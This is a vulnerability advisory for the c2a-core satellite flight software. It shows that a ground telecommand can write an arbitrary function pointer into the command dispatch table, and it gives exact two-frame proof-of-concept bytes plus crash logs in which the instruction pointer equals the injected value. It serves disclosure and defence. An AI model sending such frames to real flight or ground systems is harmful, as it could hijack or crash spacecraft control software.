### Overview

- Vendor : ISSL, The University of Tokyo
- Product : c2a-core
- Version : v3.10.1, develop commit e4bd719; the arkedge fork main commit 2d718c0a contains the same code
- Vulnerability Class : Untrusted Pointer Dereference (CWE-822)

### Description

A vulnerability was identified in ut-issl c2a-core. The affected function is `Cmd_CA_REGISTER_CMD()` of the file `src_core/TlmCmd/command_analyze.c`. The command is a dynamic registration interface: it takes a 16-bit command code and a 32-bit function address from the telecommand parameter and stores the value directly into the dispatch-table slot `cmd_table[cmd_code].cmd_func` (command_analyze.c:214). The only constraint on the write is the table bound `cmd_code < CA_MAX_CMDS` (:207); the stored address value itself is never restricted, and the source marks the handler as a low-level command for which assertions are intentionally skipped (`ローレベルコマンドなので，アサーションしない`, :213). The registration command is itself installed in the ground-reachable command table (`src_user/TlmCmd/command_definitions.c:103`, code `0x005A` per `src_user/TlmCmd/command_definitions.h:101`), so this untrusted function-pointer write is reachable from the telecommand interface: two frames sent from the ground station suffice, the first registering an attacker-chosen function pointer at an attacker-chosen command code, the second invoking that code so that `CA_execute_cmd()` performs an indirect call through the stored value (:81). The dispatch-time checks in `CA_execute_cmd()` — the code bound (:61) and the non-NULL test (:72) — cannot intercept a nonzero injected value. The demonstrated consequence is ground-reachable pollution of the command dispatch table and an indirect call whose target is fully chosen by the telecommand payload; the reproduction shows a reliable segmentation fault whose instruction pointer equals the injected value. Arbitrary code execution is not demonstrated.

### Vulnerability details

`src_user/TlmCmd/command_definitions.h:101` — the registration command is assigned a ground-reachable dispatch code:

```c
  Cmd_CODE_CA_REGISTER_CMD = 0x005A,
```

`src_user/TlmCmd/command_definitions.c:103` — and installed into the ground command table:

```c
  cmd_table[Cmd_CODE_CA_REGISTER_CMD].cmd_func = Cmd_CA_REGISTER_CMD;
```

`src_core/TlmCmd/command_analyze.c:193-214` — the registration handler reads the two parameters and performs the store:

```c
CCP_CmdRet Cmd_CA_REGISTER_CMD(const CommonCmdPacket* packet)
{
  uint8_t param_size_infos[(CA_MAX_CMD_PARAM_NUM + 1) / 2];
  CMD_CODE cmd_code = (CMD_CODE)CCP_get_param_from_packet(packet, 0, uint16_t);
  uint32_t cmd_func = CCP_get_param_from_packet(packet, 1, uint32_t);
  uint16_t ret;
  uint8_t i;

  // raw パラメタなので，引数長チェック
  if (CCP_get_param_len(packet) != 6 + sizeof(param_size_infos)) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_LENGTH);

  ret = CCP_get_raw_param_from_packet(packet, param_size_infos, sizeof(param_size_infos));
  if (ret != sizeof(param_size_infos)) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_LENGTH);

  if (cmd_code >= CA_MAX_CMDS)
  {
    // 登録指定位置がコマンド数上限を超えている場合は異常判定
    return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_PARAMETER);
  }

  // ローレベルコマンドなので，アサーションしない
  command_analyze_.cmd_table[cmd_code].cmd_func = (CCP_CmdRet (*)(const CommonCmdPacket*))cmd_func;
```

`src_core/TlmCmd/command_analyze.h:69-83` — the dispatch-table element and the command table declaration:

```c
typedef struct
{
  CCP_CmdRet (*cmd_func)(const CommonCmdPacket*);                           //!< コマンドとなる関数
  CA_PackedParamSizeInfo param_size_infos[(CA_MAX_CMD_PARAM_NUM + 1) / 2];  //!< パラメタサイズ情報
} CA_CmdInfo;

/**
 * @struct CommandAnalyze
 * @brief  CommandAnalyze の Info 構造体
 */
typedef struct
{
  CA_CmdInfo cmd_table[CA_MAX_CMDS];  //!< コマンドテーブル
  uint8_t tlm_page_no;                //!< テレメで使うページ数
} CommandAnalyze;
```

`src_user/Settings/TlmCmd/command_analyze_params.h:13-17` — the table size override in this configuration:

```c
#define CA_TLM_PAGE_SIZE (16)
// コマンドテーブルページ数
#define CA_TLM_PAGE_MAX (18)
// コマンドテーブルサイズ
#define CA_MAX_CMDS (CA_TLM_PAGE_SIZE * CA_TLM_PAGE_MAX)
```

`cmd_code` is the first 16-bit parameter and `cmd_func` the following 32-bit parameter, both decoded in network byte order. The length gate (:202) fixes the parameter layout at 6 + (CA_MAX_CMD_PARAM_NUM + 1) / 2 = 9 bytes. The target table is `CA_CmdInfo cmd_table[CA_MAX_CMDS];` (`src_core/TlmCmd/command_analyze.h:81`), whose `cmd_func` member is a `CCP_CmdRet (*)(const CommonCmdPacket*)` function pointer; `CA_MAX_CMDS` is overridden to 16 * 18 = 288 by `src_user/Settings/TlmCmd/command_analyze_params.h:13-17`. The bound check (:207) therefore limits only the table index — the address stored into the slot (:214) is the raw 32-bit parameter. The comment at :213 states the handler is a low-level command that intentionally performs no assertion: the dynamic registration interface is by design, and the defect is that this interface accepts registrations from the ground telecommand interface without a trusted-registration constraint, so any ground-originated packet can rewrite an arbitrary in-range dispatch entry with an arbitrary 32-bit value. The upstream CMD_DB likewise declares the command only as `コマンド登録コマンド` (a command-registration command).

`src_core/TlmCmd/command_analyze.c:70-82` — dispatch reads the slot back and calls through it:

```c
  cmd_func = command_analyze->cmd_table[cmd_code].cmd_func;

  if (cmd_func != NULL)
  {
    // ここで最低限のパラメタ長チェックをするが， bct_id_t など，内部定義を使っているものは各コマンド内部でもアサーションすること
    uint16_t param_len = CCP_get_param_len(packet);
    if (CA_ckeck_cmd_param_len(cmd_code, param_len) != CA_ACK_OK)
    {
      return CCP_make_cmd_ret(CCP_EXEC_ILLEGAL_LENGTH, (uint32_t)cmd_code);
    }

    return cmd_func(packet);
  }
```

`src_core/TlmCmd/packet_handler.c:239-243` — a command addressed to this OBC is passed to `CA_execute_cmd()`:

```c
  if (CCP_get_apid(packet) == CCP_APID_TO_ME)
  {
    // 自分宛てのコマンドの場合は対応処理を呼び出し。
    return CA_execute_cmd(packet);
  }
```

`src_core/TlmCmd/command_analyze.c:56-69` — the entry code-range check, before the slot is read:

```c
CCP_CmdRet CA_execute_cmd(const CommonCmdPacket* packet)
{
  CMD_CODE cmd_code = CCP_get_id(packet);
  CCP_CmdRet (*cmd_func)(const CommonCmdPacket*) = NULL;

  if (cmd_code >= CA_MAX_CMDS)
  {
    EL_record_event((EL_GROUP)EL_CORE_GROUP_COMMAND_ANALYZE,
                    CA_EL_LOCAL_ID_ILLEGAL_CMD_CODE,
                    EL_ERROR_LEVEL_LOW,
                    (uint32_t)cmd_code);
    return CCP_make_cmd_ret(CCP_EXEC_CMD_NOT_DEFINED, CA_MAX_CMDS);
  }
```

`src_core/TlmCmd/command_analyze.h:55-63` — the parameter-size enum, where zero encodes `CA_PARAM_SIZE_TYPE_NONE`:

```c
typedef enum
{
  CA_PARAM_SIZE_TYPE_NONE = 0,    //!< パラメタなし
  CA_PARAM_SIZE_TYPE_1BYTE,       //!< 1 byte
  CA_PARAM_SIZE_TYPE_2BYTE,       //!< 2 byte
  CA_PARAM_SIZE_TYPE_4BYTE,       //!< 4 byte
  CA_PARAM_SIZE_TYPE_8BYTE,       //!< 8 byte
  CA_PARAM_SIZE_TYPE_RAW = 0xf    //!< RAW パラメタ
} CA_PARAM_SIZE_TYPE;
```

Ground-originated telecommand packets reach `CA_execute_cmd()` through `PH_dispatch_command()` (`src_core/TlmCmd/packet_handler.c:242`). The entry bound check (:61) only rejects `cmd_code >= CA_MAX_CMDS`, which the injected code 256 satisfies; the non-NULL test (:72) passes for any nonzero injected value; and the parameter-length check passes because the registration frame supplies all-zero `param_size_infos`, which store `CA_PARAM_SIZE_TYPE_NONE` (`src_core/TlmCmd/command_analyze.h:57`) for every parameter slot, so a zero-length invocation is accepted. The chain is complete: two telecommand frames rewrite an arbitrary in-range dispatch entry with an arbitrary 32-bit value and immediately invoke it as a function pointer.

### PoC

The command codes in the frames below are the ones of the `src_user` configuration of the AOBC flight software repository `ut-issl/c2a-aobc` used for the reproduction. The `minimum_user` example configuration bundled with the core registers the same commands under different codes: `CA_REGISTER_CMD` 0x005A → 0x006F.

`poc/inputs/c2_arm_concat.bin` contains the two frames, concatenated in trigger order; `poc/gen_c2_inputs.py` regenerates the file and cross-checks every field against the dispatch-side decoding. The input format is one frame per command: a two-byte command code and a two-byte parameter length (both little-endian), followed by the parameters in network byte order.

Run:

```bash
./c2a_harness_asan < poc/inputs/c2_arm_concat.bin
# frame 2 ends in: AddressSanitizer: SEGV on unknown address 0x000000000001 (pc 0x000000000001)
```

Registration frame, 13 bytes (`5a000900010000000001000000`):

| offset | field | value | meaning |
|---|---|---|---|
| 0-1 | cmd_id | `5a 00` | dispatches `Cmd_CA_REGISTER_CMD` (0x005A), little-endian |
| 2-3 | param_len | `09 00` | 9 parameter bytes, little-endian |
| 4-5 | cmd_code | `00 01` | target dispatch-table index 256, network byte order |
| 6-9 | cmd_func | `00 00 00 01` | value written into `cmd_table[256].cmd_func` (:214), network byte order |
| 10-12 | param_size_infos | `00 00 00` | parameter sizes of the registered entry (all `CA_PARAM_SIZE_TYPE_NONE`) |

Invocation frame, 4 bytes (`00010000`):

| offset | field | value | meaning |
|---|---|---|---|
| 0-1 | cmd_id | `00 01` | invokes the registered command code 0x0100 (256), little-endian |
| 2-3 | param_len | `00 00` | zero-length invocation, little-endian |

Both frames are sent to the same instance in this order. The `cmd_func` bytes of the registration frame are the value stored by command_analyze.c:214; the invocation frame reaches `CA_execute_cmd()` with `cmd_code = 256` and performs the indirect call at :81.

### Observation

Three consecutive runs of the trigger input end in the same AddressSanitizer fault (poc/logs/c2_arm_concat_mf_r1.log through c2_arm_concat_mf_r3.log):

```text
[harness] frame=1 exec_sts=0 err_code=0x00000000 result=NORMAL_EXIT
[harness] frame=2 bytes_read=17 cmd_id=0x0100 declared_param_len=0 actual_bytes=0
AddressSanitizer:DEADLYSIGNAL
=================================================================
==1716983==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000001 (pc 0x000000000001 bp 0x7ffe963dbc70 sp 0x7ffe963dbc48 T0)
```

A GDB session (poc/gdb_c2_multiframe.gdb, log poc/logs/gdb_c2_multiframe.log) captures the write and the faulting call:

```text
[WP214-args] cmd_code=256 cmd_func=0x00000001
...
[WP215-after] cmd_table[256].cmd_func=0x0x1
...
[CA81-call] cmd_code=256 cmd_func=0x0x1

Program received signal SIGSEGV, Segmentation fault.
0x0000000000000001 in ?? ()
...
rip            0x1                 0x1
#0  0x0000000000000001 in ?? ()
#1  0x0000555555599abb in CA_execute_cmd (packet=0x7ffff5600040)
```

The breakpoint at :214 shows the registration writing `cmd_func = 0x00000001` into entry 256, the post-write slot reads `cmd_table[256].cmd_func = 0x1`, and the frame-2 dispatch calls it (`[CA81-call] cmd_code=256 cmd_func=0x0x1`). The faulting instruction pointer equals the 32-bit value written by the registration frame: through `cmd_table[256].cmd_func`, `CA_execute_cmd()` called the address chosen by the telecommand payload, with the injected value itself as the fault site and `CA_execute_cmd()` (command_analyze.c:81) as the caller.

Registering `0` instead of `1` (poc/inputs/c2_null_concat.bin) leaves the process alive; frame 2 returns the not-defined status and a normal exit (poc/logs/c2_null_concat_mf_r1.log):

```text
[harness] frame=2 exec_sts=4 err_code=0x00000100 result=NORMAL_EXIT
[harness] frames_total=2 result=NORMAL_EXIT
```

Sending the invocation frame without a preceding registration frame (poc/inputs/c2_call_only.bin) returns the same not-defined status and a normal exit (poc/logs/c2_call_only_mf_diag.log):

```text
[harness] frame=1 exec_sts=4 err_code=0x00000100 result=NORMAL_EXIT
[harness] frames_total=1 result=NORMAL_EXIT
```

`exec_sts=4` is `CCP_EXEC_CMD_NOT_DEFINED` (`src_core/TlmCmd/common_cmd_packet.h:45-54`): the zero case is absorbed by the non-NULL test (:72) exactly as a NULL-registered entry is. The crash therefore requires the nonzero pointer written by frame 1, and the control runs rule out the invocation frame alone as the cause. The evidence demonstrates dispatch-table pollution reachable from the telecommand interface, an indirect call through the untrusted value, and a reliable crash; arbitrary code execution is not demonstrated.

### References

- https://github.com/ut-issl/c2a-core (upstream c2a-core)
- https://github.com/arkedge/c2a-core (arkedge fork)
